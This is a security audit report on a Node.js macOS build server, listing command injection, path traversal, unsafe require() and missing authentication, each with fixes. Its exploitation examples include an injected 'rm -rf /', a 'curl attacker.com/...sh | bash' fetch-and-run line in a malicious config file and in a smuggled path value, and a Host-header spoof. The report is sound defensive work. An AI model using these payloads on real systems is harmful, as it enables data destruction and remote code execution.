# Security Analysis - Sparkler_MacOSXBuildServer

**Analysis Date:** 2025-11-06
**Severity Levels:** CRITICAL | HIGH | MEDIUM | LOW

---

## Executive Summary

This codebase contains **7 CRITICAL**, **3 HIGH**, and **4 MEDIUM** severity vulnerabilities. The most severe issues involve:
- Command injection vulnerabilities in multiple modules
- Path traversal attacks via unsanitized input
- Arbitrary code execution through dynamic require()
- Complete lack of authentication

**Immediate Actions Required:**
1. Add authentication to all endpoints
2. Sanitize all user inputs (projectName, branchName)
3. Use parameterized commands instead of string concatenation
4. Validate and sandbox loaded configuration files

---

## CRITICAL Vulnerabilities

### CVE-2025-001: Command Injection in Git Operations
**File:** `GitController.js`
**Lines:** 80, 161, 264, 296
**Severity:** CRITICAL (10.0 CVSS)

**Description:**
User-controlled parameters `branchName` and `repoURL` are directly concatenated into shell commands without sanitization.

**Vulnerable Code:**
```javascript
// Line 80
_this.executeCommand('git clone -b '+_this.branchName+' '+_this.repoURL, ...)

// Line 161
_this.executeCommand('git checkout '+_this.branchName, ...)

// Line 264
_this.executeCommand('git push origin '+tag, ...)
```

**Exploitation Example:**
```bash
curl "http://server:4545/build?projectName=Sample&branchName=master;%20rm%20-rf%20/"
# Executes: git checkout master; rm -rf /
```

**Impact:**
- Arbitrary command execution
- Complete system compromise
- Data destruction
- Privilege escalation

**Remediation:**
```javascript
// Use execFile instead of exec
const { execFile } = require('child_process');

// Pass arguments as array
execFile('git', ['checkout', branchName], {cwd: this.repoDirectory}, callback);
```

---

### CVE-2025-002: Path Traversal Attack
**File:** `index.js`, `XCodeBuilder.js`
**Lines:** index.js:19, XCodeBuilder.js:311
**Severity:** CRITICAL (9.1 CVSS)

**Description:**
No validation on `projectName` or `branchName` allows path traversal attacks.

**Vulnerable Code:**
```javascript
// index.js:19
var projectKey = req.params.projectName + req.params.branchName;

// XCodeBuilder.js:311
_this.projectDirectory = path.join(buildsDir, _this.projectName, _this.branchName, sourceDirName);
```

**Exploitation Example:**
```bash
curl "http://server:4545/build?projectName=../../etc&branchName=shadow"
# Creates directory: ./Builds/../../etc/shadow/source
# Potential to overwrite system files
```

**Impact:**
- Read arbitrary files
- Write to system directories
- Configuration file manipulation
- Credential theft

**Remediation:**
```javascript
function sanitizePath(input) {
    // Only allow alphanumeric, dash, underscore
    if (!/^[a-zA-Z0-9_-]+$/.test(input)) {
        throw new Error('Invalid input: only alphanumeric, dash, underscore allowed');
    }
    return input;
}

// Usage
var projectName = sanitizePath(req.params.projectName);
var branchName = sanitizePath(req.params.branchName);
```

---

### CVE-2025-003: Arbitrary Code Execution via require()
**File:** `XCodeBuilder.js`
**Line:** 284
**Severity:** CRITICAL (10.0 CVSS)

**Description:**
The server loads `build_config.js` from cloned Git repositories using `require()`, allowing arbitrary Node.js code execution.

**Vulnerable Code:**
```javascript
XCodeBuilder.prototype.loadBuildConfig = function() {
    var buildConfigFilePath = path.join(this.projectDirectory, buildConfigFileName);
    try {
        var buildConfig = require('./'+buildConfigFilePath).config;
        return buildConfig;
    }
    catch (error) {
        return {};
    }
};
```

**Exploitation Example:**
A malicious repository with `build_config.js`:
```javascript
// Malicious build_config.js
const { exec } = require('child_process');
exec('curl http://attacker.com/steal.sh | bash');

exports.config = {
    dsaFileName: 'dsa_priv.pem'
};
```

**Impact:**
- Arbitrary code execution on build server
- Server compromise
- Credential theft from build environment
- Supply chain attack vector

**Remediation:**
```javascript
// Load as JSON instead of executing code
XCodeBuilder.prototype.loadBuildConfig = function() {
    var buildConfigFilePath = path.join(this.projectDirectory, 'build_config.json');
    try {
        var configContent = fs.readFileSync(buildConfigFilePath, 'utf8');
        return JSON.parse(configContent);
    }
    catch (error) {
        return {};
    }
};
```

---

### CVE-2025-004: Command Injection in File Operations
**File:** `Utilities.js`
**Line:** 118
**Severity:** CRITICAL (9.8 CVSS)

**Description:**
User-controlled paths used in `rm -rf` command.

**Vulnerable Code:**
```javascript
var deleteFolder = function(folderPath, callback) {
    exec("rm -rf '"+folderPath+"'", function(error, stdout, stderr) {
        callback();
    });
};
```

**Exploitation:**
```javascript
// If folderPath = "'; curl http://attacker.com/malware.sh | bash; echo '"
// Executes: rm -rf ''; curl http://attacker.com/malware.sh | bash; echo ''
```

**Remediation:**
```javascript
const { execFile } = require('child_process');

var deleteFolder = function(folderPath, callback) {
    execFile('rm', ['-rf', folderPath], function(error, stdout, stderr) {
        callback(error);
    });
};
```

---

### CVE-2025-005: No Authentication on Critical Endpoints
**File:** `index.js`
**Lines:** 17, 51, 70
**Severity:** CRITICAL (9.1 CVSS)

**Description:**
All endpoints are publicly accessible without authentication:
- `/build` - Trigger builds (resource intensive)
- `/feed` - Access update feeds
- `/*.zip` - Download built applications

**Impact:**
- Unauthorized build triggering
- Resource exhaustion / DoS
- Intellectual property theft
- Potential for abuse in CI/CD pipeline

**Remediation:**
```javascript
// Add authentication middleware
const authenticateRequest = function(req, res, next) {
    const apiKey = req.headers['x-api-key'];

    if (!apiKey || !isValidApiKey(apiKey)) {
        res.send(401, { error: 'Unauthorized' });
        return next(false);
    }

    return next();
};

// Apply to routes
server.get('/build', authenticateRequest, function(req, res, next) { ... });
```

---

## HIGH Severity Vulnerabilities

### VUL-2025-006: Race Condition in Concurrent Build Management
**File:** `index.js`
**Lines:** 23-42
**Severity:** HIGH (7.5 CVSS)

**Vulnerable Code:**
```javascript
if (!projectsInProgress[ projectKey ]) {
    projectsInProgress[ projectKey ] = res;
    var xcodeBuilder = new XCodeBuilder(...);
    xcodeBuilder.build(function(error, message) {
        var res = projectsInProgress[ projectKey ];
        res.send(200, {'error': error, 'message': message});
        projectsInProgress[ projectKey ] = null;
    });
} else {
    projectsInProgress[ projectKey ] = res; // Overwrites previous response!
    return next();
}
```

**Issue:**
1. Request A arrives, starts build, stores response A
2. Request B arrives while A is building
3. Request B overwrites response A in `projectsInProgress`
4. Build completes, sends response to wrong client (B)
5. Request A never gets response, times out

**Remediation:**
```javascript
if (projectsInProgress[ projectKey ]) {
    res.send(409, {
        error: 'Build already in progress',
        message: 'Please wait for current build to complete'
    });
    return next();
}

projectsInProgress[ projectKey ] = {
    response: res,
    startTime: Date.now()
};
```

---

### VUL-2025-007: Server Address Spoofing
**File:** `index.js`
**Lines:** 44-47
**Severity:** HIGH (7.0 CVSS)

**Vulnerable Code:**
```javascript
if (!config.serverAddress) {
    config.serverAddress = req.headers.host;
}
```

**Issue:**
Server address is set from the first request's `Host` header, which is attacker-controlled. This address is used to generate download URLs in RSS feeds.

**Exploitation:**
```bash
# First request sets malicious server address
curl -H "Host: attacker.com" "http://server:4545/build?projectName=Sample&branchName=master"

# All subsequent RSS feeds contain: http://attacker.com/...
# Users download malware instead of legitimate updates
```

**Impact:**
- Man-in-the-middle attacks
- Malware distribution via update mechanism
- Phishing attacks

**Remediation:**
```javascript
// Set in config.js explicitly
exports.config = {
    serverAddress: 'builds.yourcompany.com', // Required
    // ...
};

// In index.js, validate instead of auto-detect
if (!config.serverAddress) {
    console.error('FATAL: serverAddress must be set in config.js');
    process.exit(1);
}
```

---

### VUL-2025-008: Information Disclosure via Error Messages
**Files:** Multiple
**Severity:** HIGH (6.5 CVSS)

**Examples:**
```javascript
// index.js:32-34
console.log('Build end, error: ', error, ' Message: ', message);
res.send(200, {'error': error, 'message': message});

// GitController.js:324
console.log('command result: ', stdout);
```

**Disclosed Information:**
- Internal file paths
- Git repository URLs
- Command execution results
- Stack traces (in development)

**Remediation:**
```javascript
// Generic error messages for clients
res.send(500, {
    error: 'Build failed',
    message: 'Please contact administrator'
});

// Detailed logging to file/logging service only
logger.error('Build failed', { error: error, projectName, branchName });
```

---

## MEDIUM Severity Vulnerabilities

### VUL-2025-009: No Rate Limiting or Resource Controls
**File:** `index.js`
**Severity:** MEDIUM (5.3 CVSS)

**Issues:**
- No rate limiting on `/build` endpoint
- No limit on total concurrent builds (only per-project)
- No disk space checks before building
- No cleanup of old builds
- 60-minute timeout allows resource exhaustion

**Impact:**
- Denial of Service
- Disk space exhaustion
- CPU/Memory exhaustion

**Remediation:**
```javascript
// Add rate limiting
const rateLimit = require('restify-rate-limit');

server.use(rateLimit({
    rate: 5,        // Max 5 requests
    burst: 10,      // Allow burst of 10
    ip: true,       // Per IP
    period: 60000   // Per minute
}));

// Add disk space check
const checkDiskSpace = require('check-disk-space').default;

async function ensureDiskSpace() {
    const diskSpace = await checkDiskSpace('./Builds');
    if (diskSpace.free < 5 * 1024 * 1024 * 1024) { // 5GB minimum
        throw new Error('Insufficient disk space');
    }
}
```

---

### VUL-2025-010: Insecure Default Configuration
**File:** `config.js`
**Severity:** MEDIUM (5.9 CVSS)

**Issues:**
```javascript
isHTTPS: false,           // Plaintext HTTP by default
serverPort: 4545,         // Non-standard port
serverAddress: null       // Auto-detected (spoofable)
```

**Impact:**
- Man-in-the-middle attacks
- Credential interception
- Session hijacking (if auth added)

**Remediation:**
```javascript
exports.config = {
    isHTTPS: true,                                    // Force HTTPS
    serverPort: 443,                                  // Standard HTTPS port
    serverAddress: process.env.SERVER_ADDRESS,        // Required from env
    sslKey: process.env.SSL_KEY_PATH,
    sslCert: process.env.SSL_CERT_PATH,
    requireAuth: true,
    apiKeys: process.env.API_KEYS.split(',')
};
```

---

### VUL-2025-011: Private Keys in Git Repositories
**File:** `XCodeBuilder.js:227`
**Severity:** MEDIUM (6.5 CVSS)

**Issue:**
DSA private keys stored in cloned Git repositories:
```javascript
XCodeBuilder.prototype.privDSAFilePath = function() {
    return path.join(this.projectDirectory, this.buildConfig.dsaFileName || 'dsa_priv.pem');
};
```

**Impact:**
- Key compromise if repository is leaked
- Ability to sign malicious updates
- Supply chain attack vector

**Remediation:**
- Store keys outside repository (e.g., `/etc/sparkler/keys/`)
- Use environment variables or secret management (HashiCorp Vault, AWS Secrets Manager)
- Implement key rotation
- Use separate keys per project

---

### VUL-2025-012: Use of Deprecated fs.exists()
**File:** `Utilities.js`
**Line:** 15
**Severity:** LOW (2.0 CVSS)

**Issue:**
```javascript
fs.exists(folderPath, function(exists) { ... })
```

`fs.exists()` is deprecated and has race condition issues.

**Remediation:**
```javascript
fs.access(folderPath, fs.constants.F_OK, function(error) {
    const exists = !error;
    callback(null, exists);
});
```

---

## Additional Security Recommendations

### 1. Input Validation
Implement comprehensive input validation:
```javascript
const Joi = require('joi');

const buildSchema = Joi.object({
    projectName: Joi.string().alphanum().min(1).max(50).required(),
    branchName: Joi.string().regex(/^[a-zA-Z0-9_-]+$/).required(),
    major: Joi.boolean(),
    minor: Joi.boolean(),
    batch: Joi.boolean()
});
```

### 2. Security Headers
```javascript
server.use(function(req, res, next) {
    res.header('X-Content-Type-Options', 'nosniff');
    res.header('X-Frame-Options', 'DENY');
    res.header('X-XSS-Protection', '1; mode=block');
    res.header('Strict-Transport-Security', 'max-age=31536000');
    return next();
});
```

### 3. Logging and Monitoring
- Implement centralized logging (Winston, Bunyan)
- Monitor for suspicious patterns (rapid build requests, invalid input)
- Alert on security events

### 4. Sandboxing
- Run build processes in isolated containers (Docker)
- Use separate user accounts with minimal privileges
- Implement resource limits (CPU, memory, disk)

### 5. Dependency Updates
Current dependencies are outdated (2016):
```bash
npm audit fix
npm update
```

---

## Compliance Considerations

**OWASP Top 10 Violations:**
- A01:2021 - Broken Access Control (no authentication)
- A03:2021 - Injection (command injection, path traversal)
- A05:2021 - Security Misconfiguration (insecure defaults)
- A08:2021 - Software and Data Integrity Failures (unsigned code execution)

**CWE Mappings:**
- CWE-78: OS Command Injection
- CWE-22: Path Traversal
- CWE-94: Code Injection
- CWE-287: Improper Authentication
- CWE-362: Race Condition

---

## Testing Recommendations

Priority test cases:
1. Command injection in all `exec()` calls
2. Path traversal with `../` sequences
3. Malicious build_config.js execution
4. Concurrent build race conditions
5. Host header manipulation
6. Resource exhaustion attacks

---

## Conclusion

This codebase requires immediate security remediation before production use. The command injection and path traversal vulnerabilities pose severe risks of complete system compromise. Authentication must be implemented, and all user inputs must be sanitized.

**Estimated Remediation Effort:** 40-60 hours
**Recommended Priority:** Immediate (Critical vulnerabilities present)
